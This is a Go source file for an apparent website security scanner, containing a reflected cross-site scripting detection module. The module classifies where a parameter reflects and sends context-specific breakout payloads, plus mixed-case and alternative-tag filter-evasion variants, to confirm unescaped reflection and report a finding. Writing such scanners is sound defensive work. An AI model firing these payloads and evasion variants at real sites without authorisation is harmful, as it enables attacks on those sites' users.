package vuln

import (
	"context"
	"fmt"
	"net/url"
	"sort"
	"strings"

	"golang.org/x/sync/errgroup"

	"github.com/IloveSinigang666/roastmywebsite/internal/core"
)

// XSS probes discovered parameters for reflected cross-site scripting,
// context-aware: it classifies WHERE the marker reflects (script block,
// HTML attribute, or raw HTML body), sends the breakout payload that fits
// that context, and tries lowercase/evasion variants when the first probe
// is stripped. Findings record the context in the description.
type XSS struct{}

func (XSS) Name() string       { return "xss" }
func (XSS) MinMode() core.Mode { return core.ModeActive }

// xssMarker is unique enough to trace in a response.
const xssMarker = "rmwx9y2q"

// markerProbe uses quotes/parens but NO angle brackets, so the reflected
// marker does not destroy the surrounding tag context we want to classify.
const markerProbe = `'"()+=` + xssMarker

// classifyContext reports where the marker reflects: "script" (inside a
// <script> block), "attribute" (inside an open tag), or "html" (raw body).
func classifyContext(body string) string {
	lower := strings.ToLower(body)
	i := strings.Index(lower, xssMarker)
	if i < 0 {
		return ""
	}
	before := lower[:i]

	scriptOpen := strings.LastIndex(before, "<script")
	if scriptOpen >= 0 && !strings.Contains(before[scriptOpen:i], "</script") {
		return "script"
	}
	lastTag := strings.LastIndex(before, "<")
	lastClose := strings.LastIndex(before, ">")
	if lastTag >= 0 && lastClose < lastTag {
		return "attribute" // inside an open tag: attribute or tag value
	}
	return "html"
}

// breakoutFor returns the executable payload for a reflection context.
func breakoutFor(context string) string {
	switch context {
	case "script":
		return `</script><img src=x onerror=` + xssMarker + `>`
	case "attribute":
		return `"><img src=x onerror=` + xssMarker + `>`
	default:
		return `<img src=x onerror=` + xssMarker + `>`
	}
}

// evasionVariants are second-round shapes for filters that strip the plain
// breakout: mixed-case handlers and alternative tags.
func evasionVariants(context string) []string {
	switch context {
	case "attribute":
		return []string{
			`"><sVg OnLoAd=` + xssMarker + `>`,
			`' onmouseover=` + xssMarker + ` x="`,
			`"><img src=x OnErRoR=` + xssMarker + `>`,
		}
	case "script":
		return []string{
			`</sCrIpT><sVg OnLoAd=` + xssMarker + `>`,
			`</script><img src=x OnErRoR=` + xssMarker + `>`,
		}
	default:
		return []string{
			`<sVg OnLoAd=` + xssMarker + `>`,
			`<img src=x OnErRoR=` + xssMarker + `>`,
			`<iframe src=javascript:` + xssMarker + `>`,
		}
	}
}

// reflectedRaw reports whether the breakout appears unescaped in the body.
// An HTML-escaped reflection renders as <img…, never raw <img.
func reflectedRaw(body string, breakout string) bool {
	return strings.Contains(body, breakout)
}

func (XSS) Run(ctx context.Context, mc *core.ModuleContext) error {
	targets := xssTargets(mc)
	g, gctx := errgroup.WithContext(ctx)
	g.SetLimit(mc.Settings.Concurrency)
	for _, p := range targets {
		p := p
		g.Go(func() error { return xssProbe(gctx, mc, p) })
	}
	return g.Wait()
}

type xssParam struct {
	u      string
	name   string
	post   bool       // probe via POST form body instead of GET query
	fields url.Values // other form fields to echo on every POST
}

func xssTargets(mc *core.ModuleContext) []xssParam {
	var out []xssParam
	seen := map[string]bool{}
	for u, names := range mc.Shared.Params() {
		for _, n := range names {
			key := u + "|" + n
			if !seen[key] {
				seen[key] = true
				out = append(out, xssParam{u: u, name: n})
			}
		}
	}
	// POST forms discovered by the crawler are high-signal targets too
	for action, fields := range mc.Shared.Forms() {
		if len(fields) > 0 {
			out = append(out, xssParam{u: action, name: fields[0], post: true, fields: formFields(fields)})
		}
	}
	if len(out) == 0 {
		base, err := core.BaseURL(mc.Settings.Target)
		if err == nil {
			out = []xssParam{{u: base, name: "q"}, {u: base, name: "search"}}
		}
	}
	// high-signal params first; shrink further when the budget is tight
	if left := mc.BudgetLeft(); left > 0 && left < int64(150) {
		if len(out) > 20 {
			out = out[:20]
		}
	}
	if len(out) > 40 {
		out = out[:40]
	}
	sort.Slice(out, func(i, j int) bool {
		if out[i].post != out[j].post {
			return out[i].post
		}
		pi, pj := core.ParamPriority(out[i].name), core.ParamPriority(out[j].name)
		if pi != pj {
			return pi < pj
		}
		if out[i].u != out[j].u {
			return out[i].u < out[j].u
		}
		return out[i].name < out[j].name
	})
	return out
}

func formFields(fields []string) url.Values {
	fv := url.Values{}
	for _, other := range fields[1:] {
		fv.Set(other, "1")
	}
	return fv
}

func xssProbe(ctx context.Context, mc *core.ModuleContext, p xssParam) error {
	send := func(val string) (*core.Probe, error) {
		if !mc.CanRequest(ctx) {
			return nil, fmt.Errorf("budget")
		}
		if p.post {
			form := url.Values{}
			for k, vs := range p.fields {
				form[k] = vs
			}
			form.Set(p.name, val)
			return mc.FetchScopedForm(ctx, p.u, form)
		}
		return mc.FetchScoped(ctx, setParamX(mc.NextPathVariant(p.u), p.name, val))
	}

	baseline, err := mc.Baseline(p.u+"|"+p.name+"|xss", func() (*core.Probe, error) {
		return send("1")
	})
	if err != nil {
		return nil
	}

	// 1. Context discovery: a marker-only probe (no angle brackets) reveals
	//    where the parameter reflects, without wasting breakout attempts.
	resp, err := send(markerProbe)
	if err != nil {
		return nil
	}
	noteWAF(mc, resp)
	ctxName := classifyContext(resp.Body)
	if ctxName == "" {
		return nil // fully encoded: parameter is safe for reflection
	}

	// 2. Context breakout + evasion rounds until the canary reflects raw.
	breakout := breakoutFor(ctxName)
	variants := append([]string{breakout}, evasionVariants(ctxName)...)
	for _, v := range variants {
		if !mc.CanRequest(ctx) {
			return nil
		}
		v = mc.EncodePayload(v)
		resp2, err := send(v)
		if err != nil {
			return nil
		}
		noteWAF(mc, resp2)
		if !reflectedRaw(resp2.Body, v) {
			continue
		}
		probeURL := setParamX(p.u, p.name, v)
		if err := mc.AddFinding(ctx, &core.Candidate{
			Title:    fmt.Sprintf("Reflected XSS (%s context) — %s", ctxName, p.name),
			Severity: core.SevHigh,
			Asset:    p.u, URL: probeURL, Kind: "xss-reflected:" + p.name,
			Description: fmt.Sprintf("The %s parameter reflects into a %s context and the context breakout (%s) is returned unescaped — a crafted link executes script in a victim's browser. Marker: %s.", p.name, ctxName, breakout, xssMarker),
			Remediation: "HTML-escape user input on output and use contextual auto-escaping templates.",
			Prior:       0.85,
			Baseline:    baseline, Payload: resp2,
			Resend: func(rctx context.Context) (*core.Probe, error) { return send(v) },
		}); err != nil {
			return err
		}
		return nil // one finding per parameter
	}
	return nil
}

func setParamX(rawURL, name, value string) string {
	return setParam(rawURL, name, value)
}
